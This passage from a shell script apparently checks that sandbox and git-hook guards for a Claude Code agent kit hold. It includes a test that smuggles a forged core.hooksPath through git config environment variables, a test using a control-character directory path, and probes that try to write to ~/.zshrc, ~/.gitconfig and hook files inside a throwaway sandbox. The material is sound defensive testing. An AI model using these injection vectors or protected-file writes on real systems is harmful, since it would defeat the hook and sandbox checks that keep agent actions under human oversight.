  else echo "selftest FAIL: --separate-git-dir MAIN worktree should be FRESH via the full ladder (rc=$rc): $out"; st=1; fi

  # hostile-$dir refusal (review round 1, item 4a, SEC M1 + REV L1): a project directory PATH
  # itself carrying a control character (a literal TAB) is refused with a STATIC line — no path
  # interpolated — before the rung leg prints anything else about it.
  ctrl_seg=$(printf 'ctrlx\011dir')
  d="$base/$ctrl_seg"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if refusal_line=$(_grepx "$out" 'refusing to evaluate'); then :; fi
  if [ "$rc" -eq 1 ] && [ -n "$refusal_line" ] && ! _has "$refusal_line" "$ctrl_seg"; then
    echo "selftest PASS: hostile \$dir rung leg -> static refusal line, no path printed"
  else
    echo "selftest FAIL: hostile \$dir rung leg should statically refuse without printing the path (rc=$rc): $out"; st=1
  fi

  # --rung1-only (review round 1, item 10, SEC M3): on a HOOKLESS qualifying tree (no .git at all),
  # certifying only the PreToolUse legs must exit 0 — the second rung is not even evaluated.
  d="$base/rung_rung1only"; mk "$d" "$MATCHER"; : > "$d/ENGINEERING-PRINCIPLES.md"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" --rung1-only "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" '--rung1-only'; then
    echo "selftest PASS: --rung1-only on a hookless qualifying tree -> rc 0, second rung not evaluated"
  else echo "selftest FAIL: --rung1-only on a hookless qualifying tree should exit 0 (rc=$rc): $out"; st=1; fi

  # MTC1-MTC5 (SWAS-577) — the in-process matcher (_has, _has_line), the rc-aware wrapper (_grepx) and the matcher grader's rc split. Each cell carries its own mutant
  # (a function redefined in a subshell, or a sed of this file into a throwaway copy): no knob.
  _mtc_nl='
'
  _mtc_h="line one${_mtc_nl}line two"
  _mtc_fn=$(sed -n '/^_has() {/,/^}/p' "$0")
  _mtc_mut=$(printf '%s\n' "$_mtc_fn" | sed 's/\*"\$2"\*) return 0/*) return 0/')
  if _has "abc def" def && ! _has "abc def" xyz && _has "abc" "" && ! _has "" x && _has "$_mtc_h" "one${_mtc_nl}line" && ! _has "$_mtc_h" "two${_mtc_nl}line"; then
    if [ -n "$_mtc_fn" ] && [ "$_mtc_mut" != "$_mtc_fn" ] && ( eval "$_mtc_mut"; _has "abc def" xyz ); then echo "selftest PASS: MTC1 — _has answers present, absent, empty-needle and multi-line questions, and an always-true mutant made by a sed of the real function text flips the absent question (the cell has teeth)"
    else echo "selftest FAIL: MTC1 — the always-true mutant of _has did not apply or did not flip the absent-needle question"; st=1; fi
  else echo "selftest FAIL: MTC1 — _has answered a present/absent/empty/multi-line question wrongly"; st=1; fi
  _mtc_fn=$(sed -n '/^_has() {/,/^}/p' "$0")
  _mtc_want="y1${_mtc_nl}n1${_mtc_nl}y2${_mtc_nl}n2${_mtc_nl}y3${_mtc_nl}n3${_mtc_nl}y4${_mtc_nl}n4"
  for _mtc_sh in sh dash bash; do
    if ! command -v "$_mtc_sh" >/dev/null 2>&1; then echo "selftest SKIP: MTC2[$_mtc_sh] — the shell is absent here"; continue; fi
    _mtc_o=$("$_mtc_sh" -c "$_mtc_fn
_has 'x a\\b y' 'a\\b' && echo y1
_has 'x ab y' 'a\\b' || echo n1
_has 'x * y' '*' && echo y2
_has 'x ab y' '*' || echo n2
_has 'x ? y' '?' && echo y3
_has 'xy' '?' || echo n3
_has 'x [ y' '[' && echo y4
_has 'x a y' '[a]' || echo n4" 2>&1)
    if [ -n "$_mtc_fn" ] && [ "$_mtc_o" = "$_mtc_want" ]; then echo "selftest PASS: MTC2[$_mtc_sh] — _has treats a backslash and the glob characters * ? [ literally"
    else echo "selftest FAIL: MTC2[$_mtc_sh] — _has mishandled a backslash or glob needle (got: $_mtc_o)"; st=1; fi
  done
  mkdir -p "$base/mtc/bin2" "$base/mtc/bin3"
  printf '#!/bin/sh\nexit 2\n' > "$base/mtc/bin2/grep"; chmod +x "$base/mtc/bin2/grep"
  printf '#!/bin/sh\nkill -TERM $$\n' > "$base/mtc/bin3/grep"; chmod +x "$base/mtc/bin3/grep"
  _mtc_r=$( _unv_f="$base/mtc/m0"; _grepx abc -q b && echo a0 || echo a$?; _grepx abc -q z && echo b0 || echo b$? )
  if [ "$_mtc_r" = "a0${_mtc_nl}b1" ] && [ ! -s "$base/mtc/m0" ]; then echo "selftest PASS: MTC3a — _grepx passes grep's rc 0 and rc 1 through and marks nothing"
  else echo "selftest FAIL: MTC3a — _grepx altered grep's own answer (got: $_mtc_r)"; st=1; fi
  for _mtc_s in 2:bin2 143:bin3; do
    _mtc_rc=${_mtc_s%%:*}; _mtc_b=${_mtc_s#*:}
    if ( _unv_f="$base/mtc/m$_mtc_b"; PATH="$base/mtc/$_mtc_b:$PATH"; export PATH
         if _mtc_x=$(_grepx abc -q b 2>&1); then :; fi
         _has "$_mtc_x" "UNVERIFIED (grep rc=$_mtc_rc)" && [ -s "$_unv_f" ] && ! _unv_end >/dev/null ); then
      echo "selftest PASS: MTC3[$_mtc_b] — a grep that exits $_mtc_rc inside \$( ) prints UNVERIFIED (grep rc=$_mtc_rc), marks the run, and _unv_end reads non-zero"
    else echo "selftest FAIL: MTC3[$_mtc_b] — an unanswered grep (rc $_mtc_rc) was not marked or not read back by _unv_end"; st=1; fi
  done
  _mtc_gx=$(sed -n '/^_grepx() {/,/^}/p' "$0")
  _mtc_gm=$(printf '%s\n' "$_mtc_gx" | sed '/>> "\$_unv_f"/d')
  if [ -n "$_mtc_gx" ] && [ "$_mtc_gm" != "$_mtc_gx" ] && ( _unv_f="$base/mtc/mm"; : > "$_unv_f"; PATH="$base/mtc/bin2:$PATH"; export PATH; eval "$_mtc_gm"
       if _mtc_x=$(_grepx abc -q b 2>&1); then :; fi
       _unv_end >/dev/null ); then echo "selftest PASS: MTC3m — with the marker write deleted from the real _grepx text (a sed), _unv_end reads clean, so MTC3's marker assertion has teeth"
  else echo "selftest FAIL: MTC3m — the marker-drop mutant of _grepx did not apply or still read non-zero: MTC3 pins nothing"; st=1; fi
  # MTC6 (SWAS-577, S-LOW-1): a marker file that is missing or unnamed reads RED, never clean; the mutant is the real _unv_end text with its existence test turned off
  _mtc_ue=$(sed -n '/^_unv_end() {/,/^}/p' "$0")
  _mtc_um=$(printf '%s\n' "$_mtc_ue" | sed 's/^  if \[ -z .*# UNVMISS$/  if false; then/')
  if [ -n "$_mtc_ue" ] && [ "$_mtc_um" != "$_mtc_ue" ] && ( _unv_f="$base/mtc/gone"; rm -f "$_unv_f"; ! _unv_end >/dev/null ) && ( _unv_f=""; ! _unv_end >/dev/null ) \
     && ( _unv_f="$base/mtc/gone"; rm -f "$_unv_f"; eval "$_mtc_um"; _unv_end >/dev/null ); then echo "selftest PASS: MTC6 — _unv_end reads RED on a missing or unnamed marker file, and the real text with its existence test off reads clean (the cell has teeth)"
  else echo "selftest FAIL: MTC6 — _unv_end did not red on a missing marker, or its mutant did not apply or still read non-zero"; st=1; fi
  # MTC4 (control 2): a ^-anchored needle matches only at a line start
  _mtc_hl=$(sed -n '/^_has_line() {/,/^}/p' "$0")
  _mtc_hm=$(printf '%s\n' "$_mtc_hl" | sed 's/\*"\$_hl_nl\$2"\*/*"$2"*/')
  if ! _has_line "see FAIL: here" FAIL && _has_line "ok${_mtc_nl}FAIL: here" FAIL && _has_line "FAIL: first" FAIL; then
    if [ -n "$_mtc_hl" ] && [ "$_mtc_hm" != "$_mtc_hl" ] && ( eval "$_mtc_hm"; _has_line "see FAIL: here" FAIL ); then echo "selftest PASS: MTC4 — _has_line matches only at a line start, and the real text with its newline anchor removed (a sed) flips the mid-line question (the cell has teeth)"
    else echo "selftest FAIL: MTC4 — the no-anchor mutant of _has_line did not apply or did not flip the mid-line question"; st=1; fi
  else echo "selftest FAIL: MTC4 — _has_line answered a mid-line / second-line / first-line question wrongly"; st=1; fi
  # MTC5 (control 3): the matcher grader splits grep's rc. A fixture grep answers rc 2 for the grader's own call only and hands every other call to the real grep.
  d="$base/mtc5"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
  mkdir -p "$base/gstub"; _mtc_rg=$(command -v grep)
  printf '%s\n' '#!/bin/sh' 'case "$*" in' '  "-Eq ^(Bash|Write|Edit|NotebookEdit|mcp__.*)$") echo "stub grep: simulated failure" >&2; exit 2 ;;' 'esac' "exec $_mtc_rg \"\$@\"" > "$base/gstub/grep"; chmod +x "$base/gstub/grep"
  if out=$(PATH="$base/gstub:$PATH" sh "$0" --rung1-only "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'grader error' && _has "$out" 'rc=2' && _has "$out" 'simulated failure' && ! _has "$out" 'does not admit mutating tool' && ! _has "$out" 'admits the mutating tools'; then
    sed '/# GWM-GE$/s/.*/              *) missing="$missing $t" ;;/' "$0" > "$base/gr_m.sh"
    if cmp -s "$0" "$base/gr_m.sh"; then echo "selftest FAIL: MTC5 — the grader mutant did not apply (nothing to mutate)"; st=1
    else
      if outm=$(PATH="$base/gstub:$PATH" sh "$base/gr_m.sh" --rung1-only "$d" 2>&1); then rcm=0; else rcm=$?; fi
      if [ "$rcm" -eq 1 ] && _has "$outm" 'does not admit mutating tool' && ! _has "$outm" 'grader error'; then echo "selftest PASS: MTC5 — a grep that answers rc 2 for the matcher call is a named grader error (rc=$rc), never 'does not admit'; restoring the old swallow reads 'does not admit' (the cell has teeth)"
      else echo "selftest FAIL: MTC5 — the old-swallow mutant did not read 'does not admit' (rc=$rcm): $outm"; st=1; fi
    fi
  else echo "selftest FAIL: MTC5 — a grep rc 2 on the matcher call must be a named grader error with rc 1 (rc=$rc): $out"; st=1; fi

  # SANITIZER-UNSET-RESTORES-EXPORTED: the bash-as-/bin/sh lock on _gw_git (see the function's header
  # below; it is the twin of inception-done.sh's (b10) leg and of scripts/kit-update.sh's).
  selftest_sanitizer_bash_unset

  _unv_end || st=1
  if [ "$st" -ne 0 ]; then echo "guard-wired --selftest: FAIL" >&2; return 1; fi
  echo "guard-wired --selftest: OK (sandbox: a sandbox-off settings file wired with the Edit denies still required; the full block, in settings.json or an adopter's settings.local.json (arrays concatenate, local scalars win), FAILs on each required key/denyWrite entry removed; the shipped deny-only overlay passes a closed schema (33 forbidden-key mutants), merged with the default passes the full grader and the tightness pin, and the old template merged with the default FAILs; --sandbox-enforce SKIP/FAIL routes against the default merged with the overlay, a granting overlay exiting 1 before the runtime starts; full/wildcard wired; no-mcp/degenerate/Read-only/partial/missing fail; rung fresh/foreign wired, absent/stale/non-exec/dangling/core-missing/tracked-missing FAIL, HEAD-less tree FAILs naming the missing first commit (never 'recopy'), no-git/CI=1/unqualifying/hooksPath-genuine N/A, linked-worktree+relative-hooksPath and --separate-git-dir and GIT_DIR-reroute and hostile-\$dir all correctly resolved, --rung1-only skips rung 2; tracked-hooks mode wired clean (main + linked worktree) and RED when the worktree hook is MODIFIED, kit-source disarm RED (local + global scope) while the adopter D2 skip holds; fixtures left in $base)"
  return 0
}

# ── selftest_sanitizer_bash_unset : the BASH-AS-/bin/sh regression lock for _gw_git
# (SANITIZER-UNSET-RESTORES-EXPORTED). It extracts the SHIPPED sanitizer from this very file (so it
# grades the deployed text, not a copy) and runs it under `bash` with the hermetic lane's face-(a)
# triad EXPORTED and a forged `core.hooksPath` applied as a TEMPORARY PREFIX on a function call. In
# bash-as-/bin/sh, `unset` of a variable that carried a prefix assignment over an ALREADY-EXPORTED one
# RESTORES the exported value instead of removing it, so an `unset`-based sanitizer lets the forged
# GIT_CONFIG_KEY_0 through and the probe prints `hooks` — the exact vector this file's own header
# calls the SEC HIGH-1 class.
# ⚠️ Under `dash` this leg is TAUTOLOGICAL (dash's unset removes the variable outright); it is kept and
# run under `bash` EXPLICITLY because macOS /bin/sh IS bash 3.2 and CI's per-PR hermetic face runs
# these selftests under the face-(a) environment. HOME/XDG_CONFIG_HOME point at the throwaway dir
# because the sanitizer deliberately does NOT strip them (see _gw_git's header).
selftest_sanitizer_bash_unset() {
  if ! command -v bash >/dev/null 2>&1; then
    echo "selftest SKIP: sanitizer bash-as-sh leg (no bash on PATH — the regression it locks is bash-only)"
    return 0
  fi
  _sbu_d=$(mktemp -d) || { echo "selftest FAIL: sanitizer bash-as-sh leg — no tmpdir"; st=1; return 1; }
  git -C "$_sbu_d" init -q >/dev/null 2>&1 || true
  # Anchored on the OPENING (security L2; `/^_gw_git/` starts at any column-0 line with that prefix).
  # TWO VECTORS (review I-1): the config-injection triad AND the LOCATOR pair — GIT_DIR/GIT_WORK_TREE
  # at a DONOR repo whose own config carries core.hooksPath — each ambient-exported and re-applied as the temporary prefix that `unset` restores. Either leak prints a value; a clean run prints nothing.
  _sbu_src=$(awk '/^_gw_git\(\) \{/,/^}$/' "$0")
  _sbu_dn=$_sbu_d/donor; { git init -q "$_sbu_dn" && git -C "$_sbu_dn" config core.hooksPath DONOR; } >/dev/null 2>&1 || true
  # `|| true`: a sanitized `git config --get` of an ABSENT key exits 1 — which is the PASSING case
  # here — and this file runs under `set -e`, so the assignment must not be the script's last act.
  _sbu_out=$( cd "$_sbu_d" && HOME="$_sbu_d" XDG_CONFIG_HOME="$_sbu_d" \
      GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.useConfigOnly GIT_CONFIG_VALUE_0=true \
      GIT_DIR="$_sbu_dn/.git" GIT_WORK_TREE="$_sbu_dn" \
      bash -c "$_sbu_src
_sbu_probe() { _gw_git config --get core.hooksPath; }
GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=hooks _sbu_probe
GIT_DIR='$_sbu_dn/.git' GIT_WORK_TREE='$_sbu_dn' _sbu_probe" 2>&1 ) || true
  rm -rf "$_sbu_d" 2>/dev/null || true
  if [ -z "$_sbu_out" ]; then
    echo "selftest PASS: _gw_git neutralizes a forged prefix-over-exported GIT_CONFIG triad AND GIT_DIR/GIT_WORK_TREE locator pair (bash-as-/bin/sh; tautological under dash)"
    return 0
  fi
  echo "selftest FAIL: _gw_git let a forged core.hooksPath through under bash-as-/bin/sh -> [$_sbu_out]"
  st=1
  return 1
}

# --- SWAS-577: the in-process matcher and the rc-aware wrapper. Below selftest() on purpose: the non-vacuity sweep mutates only lines BEFORE the marker.
# _has <haystack> <needle> — 0 iff the needle occurs in the haystack, literally (equal to grep -F for a needle with no newline). In-process: no fork, no signal, rc 0 or 1 only, so ! _has is safe.
# _has "" "" is true; no call site passes an empty needle.
_has() {
  case $1 in
    *"$2"*) return 0 ;;
  esac
  return 1
}
# _has_line <haystack> <needle> — 0 iff some line of the haystack STARTS with the needle (equal to BRE grep -q '^needle' for a needle with none of . * [ \). The newline is prepended to both sides.
_has_line() {
  _hl_nl='
'
  case "$_hl_nl$1" in
    *"$_hl_nl$2"*) return 0 ;;
  esac
  return 1
}
# _grepx <haystack> <grep-args...> — grep over a captured string, for the shapes case cannot answer (-c, an extracted line). rc 0 and 1 are grep's own answer and pass through.
# Any other rc (an error, a spawn failure, a signal) is NOT an answer: print UNVERIFIED (grep rc=N) to stderr, append one line to the marker file $_unv_f (a $( ) subshell cannot lose a file), and return 2. The verdict reads the marker, never this return code.
_grepx() {
  _gx_h=$1; shift
  _gx_rc=0
  printf '%s\n' "$_gx_h" | grep "$@" || _gx_rc=$?
  case $_gx_rc in
    0|1) return "$_gx_rc" ;;
  esac
  printf 'selftest UNVERIFIED (grep rc=%s): grep %s\n' "$_gx_rc" "$*" >&2
  printf 'rc=%s grep %s\n' "$_gx_rc" "$*" >> "$_unv_f"
  return 2
}
# _unv_end — the final verdict's read of the marker: rc 1 (and one FAIL line naming the count) when any grep call could not answer.
_unv_end() {
  if [ -z "${_unv_f:-}" ] || [ ! -f "$_unv_f" ]; then   # UNVMISS
    echo "selftest FAIL: UNVERIFIED: the marker file is missing or unnamed, so an unanswered grep could not have been recorded"
    return 1
  fi
  [ -s "$_unv_f" ] || return 0
  _un_n=0
  while IFS= read -r _un_l || [ -n "$_un_l" ]; do _un_n=$((_un_n + 1)); done < "$_unv_f"
  echo "selftest FAIL: UNVERIFIED: $_un_n grep call(s) could not answer (rc 2 or more, or a signal), so the verdict is not a PASS"
  return 1
}

# ── --sandbox-enforce: does the OS enforce the SHIPPED sandbox policy? (design §7 legs 1, 2, 3, 7)
# Applies the shipped `sandbox.filesystem` through the pinned sandbox runtime Claude Code is built on,
# in a throwaway repo with a throwaway HOME (the real home is never touched), and judges by file HASHES,
# never by exit codes. A minimal test, not an escape catalogue: plain writes to the protected paths, a
# no-sandbox negative, liveness, and one whole-tree restore.
# Exit: 0 = enforced · 1 = a protected write got through (or the negative could not write) · 2 = jq absent
#       3 = SKIP (the runtime could not start here; never a pass).
SRT_PKG='@anthropic-ai/sandbox-runtime@0.0.78'

# _se_path <settings-path> <repo> <home> -> the absolute path the runtime needs.
_se_path() {
  case "$1" in
    ./*) printf '%s\n' "$2/${1#./}" ;;
    \~) printf '%s\n' "$3" ;;
    \~/*) _rest=${1#??}; printf '%s\n' "$3/$_rest" ;;
    *) printf '%s\n' "$1" ;;
  esac
}

# _se_list <settings> <jq-array-path> <repo> <home> -> a JSON array of translated absolute paths.
_se_list() {
  jq -r "$2[]?" "$1" | while IFS= read -r _p; do _se_path "$_p" "$3" "$4"; done | jq -R 'select(length>0)' | jq -s .
}

# _se_cfg <settings> <repo> <home> <out> [nodeny|notemp] -> the runtime settings file for the default merged with the overlay.
_se_cfg() {
  _aw=$(_se_list "$1" '.sandbox.filesystem.allowWrite' "$2" "$3")
  _aw=$(printf '%s' "$_aw" | jq --arg r "$2" '. + [$r]')
  if [ "${5:-}" = notemp ]; then _aw=$(printf '%s' "$_aw" | jq 'map(select(. != "/private/var/folders" and . != "/var/folders"))'); fi
  if [ "${5:-}" = nodeny ]; then _dw='[]'; else _dw=$(_se_list "$1" '.sandbox.filesystem.denyWrite' "$2" "$3"); fi
  jq -n --argjson aw "$_aw" --argjson dw "$_dw" \
    '{network:{allowedDomains:[],deniedDomains:[]},filesystem:{denyRead:[],allowWrite:$aw,denyWrite:$dw}}' > "$4"
}

# _se_sbx <cfg> <shell-command> : run the command under the pinned runtime, inside the throwaway repo.
_se_sbx() {
  ( cd "$_se_repo" && HOME="$_se_home" npm_config_cache="$_se_cache" \
      npx -y "$SRT_PKG" --settings "$1" -- sh -c "$2" ) >>"$_se_log" 2>&1 || true
}

_se_hash() { git hash-object "$1" 2>/dev/null || echo MISSING; }

# _se_git <git-args...> : git in the throwaway repo, reading neither the operator's global/system config nor
# its hooks (a global core.hooksPath or init template would otherwise leak into the seeding and the negatives).
_se_git() {
  HOME="$_se_home" GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null \
    git -C "$_se_repo" -c user.name=gw-sandbox -c user.email=gw-sandbox@example.invalid "$@"
}

# _se_leg1 <cfg> <label> <expect: held|landed> -> 0 = every protected plain append behaved as expected,
# 1 = it did not, 3 = the runtime did not run a probe at all. Each probe also writes a sentinel under the
# allowed throwaway /tmp dir AFTER the protected write: a missing sentinel means the runtime errored (never
# counted as a refusal); a present sentinel with an unchanged hash means the write itself was refused.
_se_leg1() {
  _bad=0; _skip=0
  for _f in $_se_protected; do
    _h0=$(_se_hash "$_f"); rm -f "$_se_tmpw/ran"
    _se_sbx "$1" "echo '# x' >> '$_f'; echo ran > '$_se_tmpw/ran'"
    _h1=$(_se_hash "$_f")
    # Hash first: a landed write is a FAIL whatever the sentinel says. SKIP only when nothing changed AND
    # the sentinel is missing (the runtime never ran the probe).
    if [ "$_h0" = "$_h1" ] && [ ! -f "$_se_tmpw/ran" ]; then
      echo "SKIP: [$2] the runtime did not run the probe for ${_f#"$_se_base"/}: $(tail -n 1 "$_se_log" | cut -c1-160)"; _skip=1; continue
    fi
    if [ "$3" = held ]; then
      if [ "$_h0" = "$_h1" ]; then :; else echo "FAIL: [$2] a plain write to ${_f#"$_se_base"/} got through the sandbox (hash changed)"; _bad=1; fi
    else
      # The runtime also write-protects some paths on its own (.git/config, .git/hooks, .mcp.json), so only
      # the five that denyWrite alone carries must land here.
      case "$_f" in
        */.claude/hooks/x|*/hooks/pre-push|*/.kit/dials.conf|"$_se_home"/.zshrc|"$_se_home"/.gitconfig)
          if [ "$_h0" != "$_h1" ]; then :; else echo "FAIL: [$2] the write to ${_f#"$_se_base"/} did not land with denyWrite emptied — leg 1 would prove nothing"; _bad=1; fi ;;
      esac
    fi
  done
  [ "$_bad" -eq 0 ] || return 1
  [ "$_skip" -eq 0 ] || return 3
  return 0
}

# _se_gap -> a leg ended in "the runtime never ran a probe": SKIP (3) only if nothing has failed yet; a
# recorded failure always wins (a SKIP must never hide a FAIL).
_se_gap() {
  [ "$rc" -eq 0 ] && return 3
  echo "guard-wired --sandbox-enforce: FAIL" >&2
  return 1
}

# _se_leg7 <cfg> -> a whole-tree restore under the sandbox leaves hooks/pre-push unchanged, and (only when it
# did) the same restore with no sandbox changes it. Sets rc (shared with sandbox_enforce) on a failure.
_se_leg7() {
  _hh=$(_se_hash "$_se_repo/hooks/pre-push"); _l7=0
  _se_sbx "$1" "git checkout $_se_rev1 -- ."
  if [ "$_hh" = "$(_se_hash "$_se_repo/hooks/pre-push")" ]; then echo "PASS: [leg 7] a whole-tree restore leaves hooks/pre-push unchanged"; else echo "FAIL: [leg 7] a whole-tree restore rewrote hooks/pre-push under the sandbox"; rc=1; _l7=1; fi
  # The negative is only meaningful when leg 7 held (a rewritten file leaves the restore nothing to change).
  if [ "$_l7" -ne 0 ]; then echo "NOTE: [leg 7 negative] not evaluated, leg 7 already failed"; return 0; fi
  _se_git checkout "$_se_rev1" -- . >/dev/null 2>&1 || true
  if [ "$_hh" != "$(_se_hash "$_se_repo/hooks/pre-push")" ]; then echo "PASS: [leg 7 negative] the same restore with no sandbox changes hooks/pre-push"; else echo "FAIL: [leg 7 negative] the restore changed nothing with no sandbox — the leg proves nothing"; rc=1; fi
}

# _se_seed -> builds the throwaway repo (two revisions, hooks/pre-push differing) and home. 3 = SKIP.
_se_seed() {
  mkdir -p "$_se_repo/.claude/hooks" "$_se_repo/hooks" "$_se_repo/.kit" "$_se_home" "$_se_cache" "$_se_tmpw"
  : > "$_se_log"
  HOME="$_se_home" GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null git init -q "$_se_repo" >/dev/null 2>&1 || { echo "SKIP: git init failed"; return 3; }
  echo 'x' > "$_se_repo/.claude/hooks/x"; echo 'v1' > "$_se_repo/hooks/pre-push"; echo 'x' > "$_se_repo/.kit/dials.conf"
  mkdir -p "$_se_repo/.git/hooks"; echo 'x' > "$_se_repo/.git/hooks/x"
  echo '{}' > "$_se_repo/.mcp.json"; echo 'x' > "$_se_repo/free.txt"
  echo 'x' > "$_se_home/.zshrc"; echo 'x' > "$_se_home/.gitconfig"
  if ! { _se_git add -A >/dev/null 2>&1 && _se_git commit -q -m v1 >/dev/null 2>&1; }; then echo "SKIP: could not seed the throwaway repo"; return 3; fi
  echo 'v2' > "$_se_repo/hooks/pre-push"
  _se_git commit -q -am v2 >/dev/null 2>&1 || { echo "SKIP: could not seed the second revision"; return 3; }
  _se_rev1=$(_se_git rev-parse HEAD~1)
  _se_protected="$_se_repo/.claude/hooks/x $_se_repo/hooks/pre-push $_se_repo/.kit/dials.conf $_se_repo/.git/hooks/x $_se_repo/.git/config $_se_repo/.mcp.json $_se_home/.zshrc $_se_home/.gitconfig"
}

# _se_temp <cfg> <label> -> sets _se_mk to the directory a bare mktemp -d made under the policy ("" = refused)
# and _se_ran to 1 when the runtime ran the probe at all (the sentinel is written after the mktemp attempt).
_se_temp() {
  rm -f "$_se_tmpw/mk" "$_se_tmpw/ran"
  _se_sbx "$1" "d=\$(mktemp -d) && echo \"\$d\" > '$_se_tmpw/mk' && rmdir \"\$d\"; echo ran > '$_se_tmpw/ran'"
  _se_ran=0; [ -f "$_se_tmpw/ran" ] && _se_ran=1
  _se_mk=""; [ -s "$_se_tmpw/mk" ] && _se_mk=$(cat "$_se_tmpw/mk")
  return 0
}

# _se_leg_temp -> the macOS temp-root leg: a bare mktemp -d succeeds under the merged policy, and is refused
# with the two temp-root entries removed (else the leg proves nothing). N/A on Linux. Sets rc; returns 3 when
# the runtime never ran a probe.
_se_leg_temp() {
  [ "$(uname -s)" = Darwin ] || { echo "N/A: [temp root] macOS only (Linux mktemp honours TMPDIR and has no per-user temp root)"; return 0; }
  _tr=$(getconf DARWIN_USER_TEMP_DIR 2>/dev/null | sed 's:/*$::')
  [ -n "$_tr" ] || { echo "SKIP: [temp root] getconf DARWIN_USER_TEMP_DIR is empty"; return 3; }
  _se_temp "$_se_c" shipped
  [ "$_se_ran" -eq 1 ] || { echo "SKIP: [temp root] the runtime did not run the probe: $(tail -n 1 "$_se_log" | cut -c1-160)"; return 3; }
  case "$_se_mk" in
    "$_tr"/*) echo "PASS: [temp root] a bare mktemp -d succeeds under the merged policy" ;;
    *) echo "FAIL: [temp root] a bare mktemp -d was refused under the merged policy (allowWrite lacks the macOS temp root)"; rc=1; return 0 ;;
  esac
  _se_cfg "$_se_settings" "$_se_repo" "$_se_home" "$_se_base/notemp.json" notemp
  _se_temp "$_se_base/notemp.json" notemp
  if [ "$_se_ran" -eq 1 ] && [ -z "$_se_mk" ]; then
    echo "PASS: [temp root negative] with the two entries removed the same mktemp -d is refused, so the leg is graded"
  else
    echo "FAIL: [temp root negative] mktemp -d still succeeded with the temp root removed — the temp-root leg proves nothing"; rc=1
  fi
  return 0
}

sandbox_enforce() {
  # The OS proof runs against the shipped settings.json (the sandbox is ON there) merged with the overlay an adopter
  # copies to settings.local.json, by the documented rule (scalars local over project, filesystem arrays
  # concatenated). That is the kit's mirror, not a run of Claude Code.
  _se_settings="$1/.claude/settings.json"; _se_tmpl="$1/$SANDBOX_OVERLAY_TEMPLATE"
  command -v jq >/dev/null 2>&1 || { echo "UNVERIFIED: jq absent — cannot translate the sandbox policy; install jq" >&2; return 2; }
  [ -f "$_se_settings" ] || { echo "FAIL: $_se_settings missing — no shipped settings to merge the overlay into"; return 1; }
  [ -f "$_se_tmpl" ] || { echo "FAIL: $_se_tmpl missing — no overlay template to enforce"; return 1; }
  _se_eff=$(_gw_merge_json "$_se_settings" "$_se_tmpl" 2>/dev/null) || { echo "FAIL: could not merge $_se_settings with $_se_tmpl (invalid JSON?) — no overlay to enforce"; return 1; }
  # SWAS-462 pre-gate, BEFORE the runtime starts: a template that grants or weakens (or swaps a container's type) exits 1 here, so a SKIP can never
  # hide a widening template. Keys, container types, list shapes and present scalar pins only: the required denyWrite rows are _gw_template_check's job, and two enforce
  # fixtures cut a row on purpose and must still reach the runtime.
  _gw_bd_gate "$_se_tmpl" "$SANDBOX_OVERLAY_TEMPLATE" || return 1
  _gw_overlay_grade "$_se_tmpl" "$SANDBOX_OVERLAY_TEMPLATE" keys || return 1
  printf '%s\n' "$_se_eff" | jq -e '.sandbox.enabled == true' >/dev/null 2>&1 || { echo "FAIL: the default merged with $SANDBOX_OVERLAY_TEMPLATE does not enable the sandbox"; return 1; }
  command -v npx >/dev/null 2>&1 || { echo "SKIP: npx not found — the pinned sandbox runtime cannot be fetched"; return 3; }
  _se_base=$(mktemp -d /tmp/gw-sbx.XXXXXX) || { echo "SKIP: could not create a throwaway directory"; return 3; }
  _se_base=$( cd "$_se_base" && pwd -P )
  trap 'rm -rf "$_se_base"' EXIT HUP INT TERM
  printf '%s\n' "$_se_eff" > "$_se_base/effective.json"; _se_settings="$_se_base/effective.json"
  _se_repo="$_se_base/repo"; _se_home="$_se_base/home"; _se_cache="$_se_base/npm"; _se_log="$_se_base/runtime.log"
  _se_tmpw="$_se_base/tmpw"
  _se_seed || return $?
  _se_c="$_se_base/policy.json"; _se_cfg "$_se_settings" "$_se_repo" "$_se_home" "$_se_c"

  # Liveness first: a failure here is the runtime not starting (SKIP), never a pass and never a FAIL.
  _h0=$(_se_hash "$_se_repo/free.txt"); _se_sbx "$_se_c" "echo live >> '$_se_repo/free.txt'"
  if [ "$_h0" = "$(_se_hash "$_se_repo/free.txt")" ]; then
    echo "SKIP: the sandbox runtime could not run an ordinary write here (no network to fetch $SRT_PKG, bubblewrap/socat missing, or user namespaces blocked): $(tail -n 1 "$_se_log" | cut -c1-160)"
    return 3
  fi
  echo "PASS: [liveness] an ordinary write in the tree succeeds under the sandbox"
  rc=0
  # Leg 3 (liveness): a write under the throwaway /tmp dir, and a commit.
  _se_sbx "$_se_c" "echo live > '$_se_tmpw/w.txt'"
  if [ -s "$_se_tmpw/w.txt" ]; then echo "PASS: [liveness] a write under the throwaway /tmp dir succeeds"; else echo "FAIL: [liveness] a write under the throwaway /tmp dir was refused"; rc=1; fi
  _hd=$(_se_git rev-parse HEAD)
  _se_sbx "$_se_c" "git -c user.name=gw -c user.email=gw@example.invalid commit -q --allow-empty -m probe"
  if [ "$_hd" != "$(_se_git rev-parse HEAD)" ]; then echo "PASS: [liveness] a git commit succeeds under the sandbox"; else echo "FAIL: [liveness] a git commit was refused under the sandbox"; rc=1; fi
  # Leg 1: plain writes to every protected path are refused, hashes unchanged (a runtime error is a SKIP).
  _l1=0; _se_leg1 "$_se_c" sandbox held || _l1=$?
  [ "$_l1" -ne 3 ] || { _se_gap; return $?; }
  if [ "$_l1" -eq 0 ]; then echo "PASS: [leg 1] a plain write to each protected path is refused; every hash unchanged"; else rc=1; fi
  _se_leg7 "$_se_c"
  _lt=0; _se_leg_temp || _lt=$?
  [ "$_lt" -ne 3 ] || { _se_gap; return $?; }
  # Leg 2: the same plain writes with no sandbox DO change every protected file (the test can write).
  _bad=0
  for _f in $_se_protected; do
